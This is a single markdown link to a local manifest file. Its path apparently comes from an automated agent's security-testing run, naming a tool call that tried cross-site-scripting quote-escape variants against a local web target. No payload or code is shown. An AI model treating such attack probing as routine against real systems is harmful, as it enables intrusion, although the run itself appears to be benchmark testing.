- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/manifest.json)
